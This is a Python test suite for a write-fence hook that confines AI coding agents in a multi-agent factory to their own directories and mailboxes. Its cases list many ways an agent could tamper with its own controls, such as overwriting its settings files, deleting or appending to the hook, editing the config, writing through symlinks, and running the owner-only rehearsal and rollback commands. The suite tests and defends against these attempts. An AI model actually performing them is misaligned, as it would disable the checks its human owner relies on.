#!/usr/bin/env python3
"""Write-fence test suite. Standard library only; everything happens in a tempfile sandbox.

The sandbox is a toy factory: a factory.toml written by the suite, a tree of agent directories and mailboxes, and a
usage meter. The real hook.py is driven as a process with --config pointing at that file. Expectations come from the
fence's rules, not from the hook. Prints one result line and the failing names; exits 0 only when nothing failed."""
import hashlib
import json
import os
import shutil
import socket
import subprocess
import sys
import tempfile
import time

HERE = os.path.dirname(os.path.abspath(__file__))
FENCE = os.path.dirname(HERE)                 # <kit>/hooks/write_fence
KIT_HOOKS = os.path.dirname(FENCE)            # <kit>/hooks
SB = tempfile.mkdtemp(prefix="fence_suite_", dir="/tmp")   # v20.2 (K9): where the controls expect, whatever TMPDIR is
ROOT = os.path.join(SB, "factory")
TMP = os.path.join(SB, "tmp")
SCRATCH = os.path.join(SB, "scratch")
HOME = os.path.join(SB, "home")
CONFIG = os.path.join(ROOT, "factory.toml")
NAME = "Toyworks"                             # the toy factory's project name: the banner says "<name> write fence"
OWNER_BOX = "owner"
VAULT_DIR = "docs/vault"
ROOTS = VAULT_DIR + "/_roots"                 # where the overlay pages live: <layout.vault>/<layout.roots_dir>
HOOK_DIR = "_tools/write_fence"               # fence.hook_dir: the installed hook directory
USAGE = os.path.join("_tools", "write_fence", "usage")
NOW = 1_800_000_000  # the usage gate's clock in the suite (--now), so no case depends on the real date

# The toy roster: stem -> (type, dir, extra TOML lines)
ROSTER = {
    "vault": ("vault", VAULT_DIR, []),
    "planner": ("planner", "planner", []),
    "inspector": ("inspector", "inspector", []),
    "builders": ("room", "builders", ['also_dirs = ["site"]']),
    "readers": ("room", "readers", []),
    "indexer": ("room", "indexer", []),
    "store": ("room", "store", []),
    "daemon_a": ("room", "daemons/daemon_a", []),
    "daemon_b": ("room", "daemons/daemon_b", []),
    "millwright": ("millwright", "kit", []),
}
AGENTS = {stem: entry[1] for stem, entry in ROSTER.items()}
BOX = {stem: "issues" if entry[0] == "millwright" else stem for stem, entry in ROSTER.items()}  # v14: the millwright's
VAULT = "vault"  # the one agent with the any-mailbox lane (type vault)
results, failures = 0, []


def config_text(root=ROOT, threshold="87", fence="", gate=True, agents=None, project=None):
    """A factory.toml for the sandbox. threshold is a TOML literal, or None to leave it out; fence is extra [fence] lines;
    gate=False leaves out the whole [gate] table; agents overrides one agent's extra lines ({stem: [lines]})."""
    lines = ['[project]', 'name = "%s"' % (project or NAME), 'root = "%s"' % root, '',
             '[owner]', 'name = "Owner"', 'mailbox = "%s"' % OWNER_BOX, '',
             '[layout]', 'vault = "%s"' % VAULT_DIR, 'correspondence = "correspondence"', '',
             '[vault]', 'rules_page = "rules.md"', '',
             '[fence]', 'hook_dir = "%s"' % HOOK_DIR, 'harness_timeout_seconds = 10'] + ([fence] if fence else []) + ['']
    if gate:
        lines += ['[gate]', 'meter_file = "%s/usage/meter.json"' % HOOK_DIR] + (["threshold = %s" % threshold] if threshold is not None else []) + ['']
    for stem, (kind, directory, extra) in ROSTER.items():
        extra = (agents or {}).get(stem, extra)
        lines += ['[agents.%s]' % stem, 'type = "%s"' % kind, 'dir = "%s"' % directory] + list(extra) + ['']
    return "\n".join(lines)


def write_config(path, **kw):
    with open(path, "w") as h:
        h.write(config_text(**kw))
    return path


def set_meter(base, meter):
    """meter: dict or raw text or None (file removed). Written under <base>/_tools/write_fence/usage/meter.json."""
    d = os.path.join(base, USAGE)
    os.makedirs(d, exist_ok=True)
    path = os.path.join(d, "meter.json")
    if meter is None:
        if os.path.lexists(path):
            os.remove(path)
    else:
        with open(path, "w") as h:
            h.write(meter if isinstance(meter, str) else json.dumps(meter))


def touch(rel, text="x\n"):
    p = os.path.join(ROOT, rel)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "w") as h:
        h.write(text)


def build():
    for d in (TMP, SCRATCH, HOME):
        os.makedirs(d)
    for a, repo in AGENTS.items():
        touch(repo + "/notes.md")
        touch(repo + "/.claude/settings.json", "{}")
        touch(repo + "/.claude/settings.local.json", "{}")
        touch(repo + "/CLAUDE.md")
        touch("correspondence/%s/letter.md" % BOX[a])
        touch("correspondence/%s/handled/old.md" % BOX[a])
    touch("readers/component_a/src/mod.py")
    touch("correspondence/everybody/note.md")
    touch(HOOK_DIR + "/hook.py")
    touch(HOOK_DIR + "/policy.json", "{}")
    touch(ROOTS + "/planner.md")
    touch(ROOTS + "/inspector.md")
    write_config(CONFIG)
    os.symlink(os.path.join(ROOT, "inspector"), os.path.join(ROOT, "indexer", "link_to_inspector"))
    os.symlink(CONFIG, os.path.join(ROOT, "indexer", "link_to_config"))
    os.symlink(os.path.join(ROOT, "indexer/.claude/settings.json"), os.path.join(ROOT, "indexer", "link_to_settings"))
    os.symlink(TMP, os.path.join(ROOT, "indexer", "link_to_tmp"))
    os.symlink(os.path.join(HOME, "miniconda3", "bin", "pip"), os.path.join(TMP, "pip"))
    os.symlink(os.path.join(ROOT, "indexer"), os.path.join(TMP, "link_to_indexer"))
    os.symlink(os.path.join(ROOT, "inspector"), os.path.join(TMP, "link_to_inspector"))
    # the usage gate fails closed without a meter, so every sandbox root (the suite's ROOT and the wrapper clones' root SB)
    # starts with a reading well below the threshold; the usage_gate group changes it case by case
    for base in (ROOT, SB):
        set_meter(base, {"used_percentage": 10, "resets_at": NOW + 86400, "observed_at": NOW - 30})


def P(rel):
    return os.path.join(ROOT, rel)


def clean_env(**extra):
    env = {k: v for k, v in os.environ.items() if k not in ("FACTORY_TOML", "CLAUDE_PROJECT_DIR")}
    env.update(extra)
    return env


def drive(agent, payload, extra=None, hook=None, config=CONFIG):
    argv = [sys.executable, hook or os.path.join(FENCE, "hook.py"), "--agent", agent, "--tmp-dir", TMP]
    if config:
        argv += ["--config", config]
    argv += extra or []
    text = payload if isinstance(payload, str) else json.dumps(payload)
    r = subprocess.run(argv, input=text, capture_output=True, text=True, env=clean_env(HOME=HOME), timeout=60)
    return r.returncode, r.stderr


def record(name, ok, detail=""):
    global results
    results += 1
    if not ok:
        failures.append(name + (" :: " + detail.strip().replace("\n", " | ")[:200] if detail else ""))


def expect(name, agent, tool, tool_input, code, rule=None, cwd=None, scratch=True, agent_id=None, stdin=None, hook=None, config=CONFIG,
           agent_type=None):
    payload = {"tool_name": tool, "tool_input": tool_input, "cwd": cwd or ROOT}
    if scratch:
        payload["scratchpad_dir"] = SCRATCH
    if agent_id:
        payload["agent_id"] = agent_id
    if agent_type:                     # v17.6: the subagent's name, as the hook input carries it inside one
        payload["agent_type"] = agent_type
    got, err = drive(agent, payload if stdin is None else stdin, hook=hook, config=config)
    ok = got == code
    if ok and code == 2:
        first = err.splitlines()[0] if err else ""
        ok = ("[%s]" % rule in first if rule else "[" in first) and (rule in ("FAIL_CLOSED", "UNRESOLVED") or "lane" in err.lower())
    record(name, ok, "exit %s want %s; %s" % (got, code, err))


def W(name, agent, path, code, rule=None, tool="Write", **kw):
    key = "notebook_path" if tool == "NotebookEdit" else "file_path"
    expect("%s [%s %s]" % (name, agent, tool), agent, tool, {key: path, "content": "y"}, code, rule, **kw)


def B(name, agent, cmd, code, rule=None, **kw):
    expect("%s [%s bash]" % (name, agent), agent, "Bash", {"command": cmd}, code, rule, **kw)


def lanes():
    others = list(AGENTS)
    for i, a in enumerate(others):
        repo, nxt = AGENTS[a], others[(i + 1) % len(others)]
        for tool in ("Write", "Edit", "MultiEdit", "NotebookEdit"):
            W("own repo allowed", a, P(repo + "/notes.md"), 0, tool=tool)
        W("own repo new file", a, P(repo + "/sub/new.md"), 0)
        W("own mailbox", a, P("correspondence/%s/a-new-letter.md" % BOX[a]), 0)
        # the review of #36: a letter already there is never written again, its own mailbox or handled/ alike
        W("own mailbox: a letter already there is kept", a, P("correspondence/%s/letter.md" % BOX[a]), 2, "LETTER_KEPT")
        W("own handled: a filed letter is kept", a, P("correspondence/%s/handled/old.md" % BOX[a]), 2, "LETTER_KEPT")
        W("own mailbox package dir", a, P("correspondence/%s/pkg/deep/f.md" % BOX[a]), 0)
        W("everybody edit in place", a, P("correspondence/everybody/note.md"), 0)
        W("everybody new", a, P("correspondence/everybody/new.md"), 0)
        W("scratchpad", a, os.path.join(SCRATCH, "s.txt"), 0)
        W("system temp", a, os.path.join(TMP, "t.txt"), 0)
        W("no scratchpad field, scratch path refused", a, os.path.join(SCRATCH, "s.txt"), 2, "OUT_OF_LANE", scratch=False)
        B("bash own repo", a, "echo hi > %s" % P(repo + "/b.md"), 0)
        B("bash /dev/null", a, "echo hi > /dev/null", 0)
        # neighbours
        W("sibling repo refused", a, P(AGENTS[nxt] + "/notes.md"), 2, "OUT_OF_LANE")
        W("root file refused", a, P("stray.md"), 2, "OUT_OF_LANE")
        W("correspondence root file refused" if a != VAULT else "vault correspondence root ok", a, P("correspondence/stray.md"), 0 if a == VAULT else 2, None if a == VAULT else "OUT_OF_LANE")
        if a == VAULT:
            W("vault any handled: a filed letter is kept (review #36)", a, P("correspondence/indexer/handled/old.md"), 2,
              "LETTER_KEPT")
            W("vault any mailbox: a letter there is kept (review #36)", a, P("correspondence/indexer/letter.md"), 2,
              "LETTER_KEPT")
            W("vault any mailbox: a new letter", a, P("correspondence/indexer/2027-01-15-%s-a-new-letter.md" % a), 0)
            B("vault rm in mailbox", a, "rm %s" % P("correspondence/indexer/letter.md"), 0)
            continue
        W("letter new file in other inbox", a, P("correspondence/%s/2027-01-15-%s-new-letter.md" % (BOX[nxt], a)), 0)
        W("overwrite existing letter refused", a, P("correspondence/%s/letter.md" % BOX[nxt]), 2, "LETTER_KEPT")
        W("edit existing letter refused", a, P("correspondence/%s/letter.md" % BOX[nxt]), 2, "LETTER_KEPT", tool="Edit")
        W("letter below other handled refused", a, P("correspondence/%s/handled/new.md" % BOX[nxt]), 2, "MAILBOX_HANDLED")
        W("letter nested refused", a, P("correspondence/%s/pkg/new.md" % BOX[nxt]), 2, "MAILBOX_LETTER_ONLY")
        W("letter non-md refused", a, P("correspondence/%s/new.txt" % BOX[nxt]), 2, "MAILBOX_LETTER_ONLY")
        B("delete in other mailbox", a, "rm %s" % P("correspondence/%s/letter.md" % BOX[nxt]), 2, "MAILBOX_LETTER_ONLY")
        B("move out of other mailbox", a, "mv %s %s" % (P("correspondence/%s/letter.md" % BOX[nxt]), P(repo + "/taken.md")), 2, "MAILBOX_LETTER_ONLY")
        B("rename in other mailbox", a, "mv %s %s" % (P("correspondence/%s/letter.md" % BOX[nxt]), P("correspondence/%s/renamed.md" % BOX[nxt])), 2, "LETTER_MOVES")
        # the review of #36: only the vault moves a letter into another mailbox
        B("file letter to other inbox by mv", a, "mv %s %s" % (P("correspondence/%s/letter.md" % BOX[a]), P("correspondence/%s/from_%s.md" % (BOX[nxt], a))),
          0 if a == VAULT else 2, None if a == VAULT else "LETTER_MOVES")
        B("file letter into own handled by mv", a, "mv %s %s" % (P("correspondence/%s/letter.md" % BOX[a]), P("correspondence/%s/handled/letter.md" % BOX[a])), 0)
        B("cp letter into other inbox", a, "cp %s %s" % (P(repo + "/notes.md"), P("correspondence/%s/2027-01-15-%s-cp.md" % (BOX[nxt], a))), 0)
        B("cp over other's letter", a, "cp %s %s" % (P(repo + "/notes.md"), P("correspondence/%s/letter.md" % BOX[nxt])), 2, "LETTER_KEPT")
        B("sed -i in other mailbox", a, "sed -i s/x/y/ %s" % P("correspondence/%s/letter.md" % BOX[nxt]), 2, "LETTER_KEPT")
        B("delete from everybody", a, "rm %s" % P("correspondence/everybody/note.md"), 2, "BROADCAST_DELETE")
        B("bash sibling repo redirect", a, "echo hi > %s" % P(AGENTS[nxt] + "/x.md"), 2, "OUT_OF_LANE")


def prohibitions():
    kit_file = os.path.join(KIT_HOOKS, "factory_config.py")   # the kit's own hooks folder: protected from everyone
    for a, repo in AGENTS.items():
        if a == "planner":
            continue
        for name in ("settings.json", "settings.local.json"):
            W("own %s refused" % name, a, P(repo + "/.claude/" + name), 2, "FENCE_FILES")
        W("nested settings.json refused", a, P(repo + "/sub/settings.json"), 2, "FENCE_FILES")
        W("settings.json in scratchpad refused", a, os.path.join(SCRATCH, "settings.json"), 2, "FENCE_FILES")
        W("settings.json in tmp refused", a, os.path.join(TMP, "settings.local.json"), 2, "FENCE_FILES")
        W("relative settings refused", a, ".claude/settings.json", 2, "FENCE_FILES", cwd=P(repo))
        W("hook.py refused", a, P(HOOK_DIR + "/hook.py"), 2, "FENCE_FILES")
        W("a file in the hook dir refused", a, P(HOOK_DIR + "/policy.json"), 2, "FENCE_FILES")
        W("new file in hook dir refused", a, P(HOOK_DIR + "/tests/x.py"), 2, "FENCE_FILES")
        W("factory.toml refused", a, CONFIG, 2, "FENCE_FILES")
        W("the kit's hooks folder refused", a, kit_file, 2, "FENCE_FILES")
        W("a new file in the kit's hooks folder refused", a, os.path.join(KIT_HOOKS, "new_hook", "x.py"), 2, "FENCE_FILES")
        UP = "../" * (repo.rstrip("/").count("/") + 1)   # from the repo to the factory root, whatever its depth
        W("relative hook path refused", a, UP + HOOK_DIR + "/hook.py", 2, "FENCE_FILES", cwd=P(repo))
        W("relative factory.toml refused", a, UP + "factory.toml", 2, "FENCE_FILES", cwd=P(repo))
        W("dotdot into hook dir refused", a, P(repo + "/" + UP + HOOK_DIR + "/policy.json"), 2, "FENCE_FILES")
        B("bash redirect into settings", a, "echo {} > %s" % P(repo + "/.claude/settings.json"), 2, "FENCE_FILES")
        B("bash tee into settings", a, "echo {} | tee %s" % P(repo + "/.claude/settings.local.json"), 2, "FENCE_FILES")
        B("bash redirect into hook", a, "echo x >> %s" % P(HOOK_DIR + "/hook.py"), 2, "FENCE_FILES")
        B("bash cp over factory.toml", a, "cp %s %s" % (P(repo + "/notes.md"), CONFIG), 2, "FENCE_FILES")
        B("bash redirect into the kit's hooks", a, "echo x >> %s" % kit_file, 2, "FENCE_FILES")
        B("bash rm hook", a, "rm %s" % P(HOOK_DIR + "/hook.py"), 2, "FENCE_FILES")
        B("bash sed -i settings", a, "sed -i s/a/b/ %s" % P(repo + "/.claude/settings.json"), 2, "FENCE_FILES")
        B("bash mv settings out", a, "mv %s %s" % (P(repo + "/.claude/settings.json"), os.path.join(TMP, "s.bak")), 2, "FENCE_FILES")
        W("own CLAUDE.md is in lane (decision)", a, P(repo + "/CLAUDE.md"), 0)
        W("other's CLAUDE.md refused", a, P("planner/CLAUDE.md" if a != "planner" else "inspector/CLAUDE.md"), 2, "OUT_OF_LANE")
    # symlinks (indexer has links in its own repo)
    W("symlink to factory.toml refused", "indexer", P("indexer/link_to_config"), 2, "FENCE_FILES")
    W("symlink to settings refused", "indexer", P("indexer/link_to_settings"), 2, "FENCE_FILES")
    B("bash redirect through symlink to factory.toml", "indexer", "echo x > %s" % P("indexer/link_to_config"), 2, "FENCE_FILES")
    W("symlink out to sibling repo refused", "indexer", P("indexer/link_to_inspector/notes.md"), 2, "OUT_OF_LANE")
    W("symlink in lane to tmp allowed", "indexer", P("indexer/link_to_tmp/f.txt"), 0)
    W("symlink in tmp to own repo allowed", "indexer", os.path.join(TMP, "link_to_indexer", "f.md"), 0)
    W("symlink in tmp to sibling repo refused", "indexer", os.path.join(TMP, "link_to_inspector", "f.md"), 2, "OUT_OF_LANE")
    W("symlink named settings.json refused", "indexer", P("indexer/x/settings.json"), 2, "FENCE_FILES")
    # v17.5 (K1): the planner has no exception: no other agent's settings, rules or page
    o = "planner"
    for a, repo in AGENTS.items():
        if a == o:
            continue
        for name in ("settings.json", "settings.local.json"):
            W("planner refused %s settings" % a, o, P(repo + "/.claude/" + name), 2, "FENCE_FILES")
        W("planner refused %s CLAUDE.md" % a, o, P(repo + "/CLAUDE.md"), 2, "OUT_OF_LANE")
        B("planner bash redirect to %s settings refused" % a, o, "echo {} > %s" % P(repo + "/.claude/settings.json"), 2, "FENCE_FILES")
        W("planner does not write %s notes" % a, o, P(repo + "/notes.md"), 2, "OUT_OF_LANE")
    W("planner refused a root page", o, P(ROOTS + "/inspector.md"), 2, "OUT_OF_LANE")
    # its old right to change the fence is withdrawn (the BRIEF): the hook files are the owner's
    W("planner refused the installed hook", o, P(HOOK_DIR + "/hook.py"), 2, "FENCE_FILES")
    W("planner refused a file in the hook dir", o, P(HOOK_DIR + "/policy.json"), 2, "FENCE_FILES")
    B("planner bash redirect into the hook dir refused", o, "echo x > %s" % P(HOOK_DIR + "/hook.py"), 2, "FENCE_FILES")
    W("planner refused factory.toml", o, CONFIG, 2, "FENCE_FILES")
    B("planner bash redirect into factory.toml refused", o, "echo x >> %s" % CONFIG, 2, "FENCE_FILES")
    W("planner refused the kit's hooks folder", o, kit_file, 2, "FENCE_FILES")
    W("planner own CLAUDE.md refused", o, P("planner/CLAUDE.md"), 2, "OWN_ROOT")
    W("planner own settings refused", o, P("planner/.claude/settings.json"), 2, "OWN_ROOT")
    W("planner own settings.local refused", o, P("planner/.claude/settings.local.json"), 2, "OWN_ROOT")
    W("planner own .claude other file refused", o, P("planner/.claude/agents/x.md"), 2, "OWN_ROOT")
    W("planner own root page refused", o, P(ROOTS + "/planner.md"), 2, "OWN_ROOT")
    B("planner bash own root refused", o, "echo x > %s" % P("planner/CLAUDE.md"), 2, "OWN_ROOT")
    W("planner nested own settings refused", o, P("planner/sub/settings.json"), 2, "FENCE_FILES")
    W("planner settings outside any repo refused", o, os.path.join(TMP, "settings.json"), 2, "FENCE_FILES")
    W("planner root page via .. refused", o, P("planner/../" + ROOTS + "/planner.md"), 2, "OWN_ROOT")
    W("the vault agent writes root pages (own repo)", VAULT, P(ROOTS + "/inspector.md"), 0)
    kit_inside_lane()


def kit_inside_lane():
    """The kit's hooks folder is refused even when it lies inside the writer's own lane: a copy of the kit at the
    millwright's directory, driven as that copy's own hook."""
    kit = P(AGENTS["millwright"])
    shutil.copytree(KIT_HOOKS, os.path.join(kit, "hooks"), ignore=shutil.ignore_patterns("tests", "__pycache__"))
    hook = os.path.join(kit, "hooks", "write_fence", "hook.py")
    m = "millwright"
    # v20.5: the rest of the kit copy is refused too, by its own rule: no agent writes the installed kit
    W("kit copy: the rest of it refused too (v20.5)", m, os.path.join(kit, "README.md"), 2, "KIT", hook=hook)
    W("kit copy: its hook.py refused in the own lane", m, hook, 2, "FENCE_FILES", hook=hook)
    W("kit copy: its config module refused in the own lane", m, os.path.join(kit, "hooks", "factory_config.py"), 2, "FENCE_FILES", hook=hook)
    W("kit copy: its gate module refused in the own lane", m, os.path.join(kit, "hooks", "usage_gate", "usage_gate.py"), 2, "FENCE_FILES", hook=hook)
    B("kit copy: bash rm in its hooks refused", m, "rm %s" % os.path.join(kit, "hooks", "README.md"), 2, "FENCE_FILES", hook=hook)
    W("kit copy: planner refused its hooks", "planner", os.path.join(kit, "hooks", "factory_config.py"), 2, "FENCE_FILES", hook=hook)


WINDOW = "_tools/fleet/update-window.json"  # ops.update_window's default under layout.tools_dir


def set_window(window):
    """window: dict, raw text, or None (removed)."""
    path = P(WINDOW)
    os.makedirs(os.path.dirname(path), exist_ok=True)
    if window is None:
        if os.path.lexists(path):
            os.remove(path)
        return
    with open(path, "w") as h:
        h.write(window if isinstance(window, str) else json.dumps(window))


def update_window():
    """While fleet-apply kit holds a window open, the millwright writes exactly the listed files, settings included;
    nothing else changes, and nobody writes the window itself."""
    m, i = "millwright", "indexer"
    kit_file = os.path.join(KIT_HOOKS, "README.md")
    listed = ["builders/CLAUDE.md", "indexer/.claude/settings.json", "factory.toml", WINDOW, kit_file, "readers"]
    open_for = lambda agent, expires: {"release": "v99", "agent": agent, "paths": listed, "expires_at": expires}  # noqa: E731
    later, earlier = time.time() + 3600, time.time() - 60

    W("no window: millwright refused another agent's CLAUDE.md", m, P("builders/CLAUDE.md"), 2, "OUT_OF_LANE")
    set_window(open_for(m, later))
    W("window: millwright writes a listed CLAUDE.md", m, P("builders/CLAUDE.md"), 0)
    W("window: millwright edits a listed CLAUDE.md", m, P("builders/CLAUDE.md"), 0, tool="Edit")
    B("window: millwright bash redirect into a listed file", m, "echo x > %s" % P("builders/CLAUDE.md"), 0)
    W("window: millwright writes a listed settings.json", m, P("indexer/.claude/settings.json"), 0)
    W("window: an unlisted file in the same repo stays refused", m, P("builders/notes.md"), 2, "OUT_OF_LANE")
    W("window: an unlisted settings file stays refused", m, P("builders/.claude/settings.json"), 2, "FENCE_FILES")
    W("window: a listed folder does not open the files below it", m, P("readers/x.md"), 2, "OUT_OF_LANE")
    B("window: deleting a listed file stays refused", m, "rm %s" % P("builders/CLAUDE.md"), 2)
    W("window: factory.toml refused even when listed", m, CONFIG, 2, "FENCE_FILES")
    W("window: the window file refused even when listed", m, P(WINDOW), 2, "FENCE_FILES")
    W("window: the kit's hooks refused even when listed", m, kit_file, 2, "FENCE_FILES")
    W("window: another agent gains nothing from it", i, P("builders/CLAUDE.md"), 2, "OUT_OF_LANE")
    W("window: the planner cannot write the window", "planner", P(WINDOW), 2, "FENCE_FILES")
    B("window: bash redirect into the window refused", "planner", "echo {} > %s" % P(WINDOW), 2, "FENCE_FILES")
    set_window(open_for(i, later))
    W("window naming a non-millwright agent opens nothing", i, P("builders/CLAUDE.md"), 2, "OUT_OF_LANE")
    set_window(open_for(m, earlier))
    W("expired window: millwright refused", m, P("builders/CLAUDE.md"), 2, "OUT_OF_LANE")
    for label, bad in (("garbage", "{nope"), ("a list", "[]"), ("no expiry", {"agent": m, "paths": listed}),
                       ("text expiry", {"agent": m, "paths": listed, "expires_at": "later"}),
                       ("boolean expiry", {"agent": m, "paths": listed, "expires_at": True}),
                       ("paths not a list", {"agent": m, "paths": "builders/CLAUDE.md", "expires_at": later})):
        set_window(bad)
        W("malformed window (%s) is closed" % label, m, P("builders/CLAUDE.md"), 2, "OUT_OF_LANE")
    set_window(None)
    W("window removed: millwright refused again", m, P("builders/CLAUDE.md"), 2, "OUT_OF_LANE")



def v18_1_window_upkeep():
    """v18.1 (K1): the millwright changes a crew repository's CLAUDE.md at or above its import line, with the Write or
    Edit tool, when and only when an open update window lists that file; the commit of that file alone, in the form
    the upkeep lane already allows, passes after it. The first factory's install, 2026-11-22: the window listed four
    such files and the fence refused each edit with RULES_UPKEEP."""
    m = "millwright"
    crew = P("builders/CLAUDE.md")
    os.makedirs(P("builders/.git"), exist_ok=True)
    old = "@../vault/_roots/builders.md\n"
    body = "\n# builders\n\nThe builders' own notes.\n"
    touch("builders/CLAUDE.md", old + body)
    new = "@%s/builders.md\n" % P(ROOTS)
    later, earlier = time.time() + 3600, time.time() - 60
    listing = lambda paths, expires: {"release": "v99", "agent": m, "paths": paths, "expires_at": expires}  # noqa: E731

    def edit(name, agent, code, rule=None):
        expect(name + " [%s Edit]" % agent, agent, "Edit", {"file_path": crew, "old_string": old, "new_string": new}, code, rule)

    set_window(listing(["builders/CLAUDE.md"], later))
    edit("v18.1 window upkeep: the millwright edits a listed crew CLAUDE.md's import line", m, 0)
    expect("v18.1 window upkeep: and writes it whole with a new import line [millwright Write]", m, "Write",
           {"file_path": crew, "content": new + body}, 0)
    B("v18.1 window upkeep: the commit of that file alone, in the upkeep lane's form", m,
      "git -C %s commit -m 'the import line, as the update window lists it' -- CLAUDE.md" % P("builders"), 0)
    B("v18.1 window upkeep: a shell write of the listed file stays refused (sed -i)", m,
      "sed -i '1s|.*|%s|' %s" % (new.strip(), crew), 2, "RULES_UPKEEP")
    for agent in ("builders", "planner", "vault"):
        edit("v18.1 window upkeep: the same edit as %s is refused" % agent, agent, 2)
    set_window(None)
    edit("v18.1 window upkeep: no window: refused", m, 2, "RULES_UPKEEP")
    set_window(listing(["builders/CLAUDE.md"], earlier))
    edit("v18.1 window upkeep: an expired window: refused", m, 2, "RULES_UPKEEP")
    set_window(listing(["readers/CLAUDE.md"], later))
    edit("v18.1 window upkeep: a window that lists another file: refused", m, 2, "RULES_UPKEEP")
    set_window(None)
    # the review of #34 (item 3): an import in the middle of a line, as the documentation shows one ("See @README for
    # ..."), is an import the guard counts; an address or a code span is not
    def below(name, agent, text, code, rule=None):
        expect(name + " [%s Edit]" % agent, agent, "Edit", {"file_path": crew, "old_string": "The builders' own notes.",
                                                          "new_string": text}, code, rule)
    for agent in (m, "builders"):
        below("review #34: an import inside a sentence below the import line is refused", agent,
              "The builders' own notes; see @/some/file for more.", 2, "RULES_UPKEEP")
    below("review #34: an address with an @ in it is no import", "builders", "The builders' own notes (mail a@b.example).", 0)
    below("review #34: an @ inside a code span is no import", "builders", "The builders' own notes, `@/some/file`.", 0)
    below("#34's follow-up 2: an @ inside a tilde fence is no import", "builders",
          "The builders' own notes.\n\n~~~\nsee @/some/file\n~~~", 0)
    # v18.1 (K4): the read-back is the millwright's; it changes nothing, and every other agent is refused it
    B("v18.1 window check: the millwright reads its window back", m, "factory window check", 0)
    for agent in ("builders", "planner", "vault", "inspector"):
        B("v18.1 window check: refused to %s" % agent, agent, "factory window check", 2, "WINDOW_CHECK")



def v18_2_orders():
    """v18.2 (K1): the kit issues work-order numbers; `factory order` is the planner's alone."""
    B("v18.2 orders: the planner takes a number", "planner", "factory order new p1-t2-builders builders", 0)
    for agent in ("builders", "vault", "inspector", "millwright"):
        B("v18.2 orders: refused to %s" % agent, agent, "factory order new p1-t2-builders builders", 2, "ORDERS")


def v2_0_0_tags():
    """v2.0.0 (part 1, K7): no agent makes, moves or deletes a git tag; a list of them passes."""
    repo = P(AGENTS["builders"])
    for cmd in ("git tag v0.3.0", "git tag -a v0.3.0 -m closed", "git -C %s tag -f v0.3.0 HEAD" % repo, "git tag -d v0.3.0",
                "bash -c 'git tag v0.3.0'", "git update-ref refs/tags/v0.3.0 HEAD", "git update-ref --stdin",
                "git tag --sort=refname v0.4.0", "git tag --column v0.4.0", "git tag -a v0.4.0 -m -v", "git tag -n3 -d v0.3.0",
                "git fetch . HEAD:refs/tags/v0.4.0", "git push . HEAD:refs/tags/v0.4.0", "git push origin :refs/tags/v0.3.0",
                "git push origin --delete v0.3.0", "git pull . HEAD:refs/tags/v0.4.0", "git symbolic-ref refs/tags/v0.4.0 refs/heads/main",
                "git update-ref --std", "git push . --del v0.4.0", "git push origin -fd v0.3.0", "git fetch origin tag v0.3.0",
                "git fetch -f --tags", "git fetch -ft", "git push -f --tags", "git push --mirror", "git push -f origin refs/tags/v0.3.0",
                "git fetch --prune --prune-tags origin", "git fetch -pP origin", "git fetch origin '+refs/*:refs/*'",
                "git push --follow-tags origin main", "git update-ref --s", "git push --m origin"):
        for agent in ("builders", "vault", "millwright"):
            B("v2.0.0: no agent tags: %s" % cmd[:48], agent, cmd, 2, "NO_TAG")
    for cmd in ("git tag", "git tag --list 'v0*'", "git tag -l", "git tag --contains HEAD", "git tag --sort=-creatordate", "git tag -l --sort refname 'v0*'",
                "git tag -n3 v0.3.0", "git push origin main", "git push origin HEAD:refs/heads/work", "git fetch origin",
                "git pull --rebase origin main", "git symbolic-ref HEAD", "git push -u origin HEAD", "git fetch --prune origin",
                "git tag -ln1", "git tag -l --omit-empty --color=never", "git tag -h", "git pull -rtrue origin main",
                "git pull -s recursive -Xtheirs origin main", "git push --force-with-lease origin work", "git push --set-upstream origin work",
                "git show v0.3.0", "git update-ref refs/heads/work HEAD"):
        B("v2.0.0: a tag is read: %s" % cmd[:48], "builders", "cd %s && %s" % (repo, cmd), 0)


def v2_0_0_tag_files():
    """v2.0.0 (part 1, K7): nor by writing the file git keeps one in."""
    for rel in (".git/refs/tags/v0.4.0", ".git/packed-refs"):
        W("v2.0.0: no agent writes %s" % rel, "builders", P("builders/" + rel), 2, "NO_TAG")
        B("v2.0.0: nor by bash, %s" % rel, "builders", "echo x > %s" % P("builders/" + rel), 2, "NO_TAG")
    B("v2.0.0: nor removes a tag's file", "builders", "rm %s" % P("builders/.git/refs/tags/v0.4.0"), 2, "NO_TAG")
    B("v2.0.0: nor the folder above them", "builders", "rm -r %s" % P("builders/.git/refs"), 2, "NO_TAG")
    W("v2.0.0: a branch's own file is git's", "builders", P("builders/.git/refs/heads/work"), 0)


def rulings_48_owner_only():
    """The owner's rulings of 2026-12-05 on #48 (3): the rehearsal and the way back are the owner's alone. The fence
    refuses them to every agent type, by `factory rehearsal`, by the rehearsal's own file, and by any way-back/back.py,
    however it is run; a command that only reads them, or a file of another name, passes."""
    run = [
        "factory rehearsal make --apply --yes",
        "factory rehearsal remove --apply",
        "factory rehearsal read",
        "bash -c 'factory rehearsal make --apply --yes'",
        "python3 %s/bin/rehearsal.py make --apply" % P(AGENTS["millwright"]),
        "python3 %s --apply --accept-loss 0123456789" % P("way-back/back.py"),
        "python3 -I %s --apply" % P("way-back/back.py"),
        "cd %s && python3 way-back/back.py --apply" % P(""),
        "cd %s && ./back.py" % P("way-back"),
        "%s --apply" % P("way-back/back.py"),
        "factory versions back",                # v2.0.0, part 2: wherever the text has it, as the machine's settings do
        "factory versions",
        "python3 -X dev %s/bin/factory versions back" % os.path.dirname(KIT_HOOKS),
        "factory push key --expires never",     # v2.0.0, part 3
        "sudo -n /usr/local/sbin/fleet-push-toyworks store",
    ]
    for agent in AGENTS:
        for cmd in run:
            B("rulings 48: the owner's alone: %s" % cmd[:48], agent, cmd, 2, "OWNER_ONLY")
    B("rulings 48: a back.py of another folder is not the way back", "builders",
      "python3 %s/tools/back.py" % P(AGENTS["builders"]), 0)
    B("v2.0.0: reading what the command does passes", "millwright", "timeout 20 cat %s/bin/versions.py" % os.path.dirname(KIT_HOOKS), 0)
    B("v2.0.0: reading what the push helper does passes", "millwright", "timeout 20 cat %s/bin/fleet-push" % os.path.dirname(KIT_HOOKS), 0)
    B("rulings 48: grep for the word passes", "builders", "grep -rn rehearsal %s" % P(AGENTS["builders"]), 0)
    B("rulings 48: reading the way back passes", "millwright", "cat %s" % P("way-back/back.py"), 0)
    B("rulings 48: reading the rehearsal passes", "millwright", "sed -n 1,20p %s/bin/rehearsal.py" % P(AGENTS["millwright"]), 0)


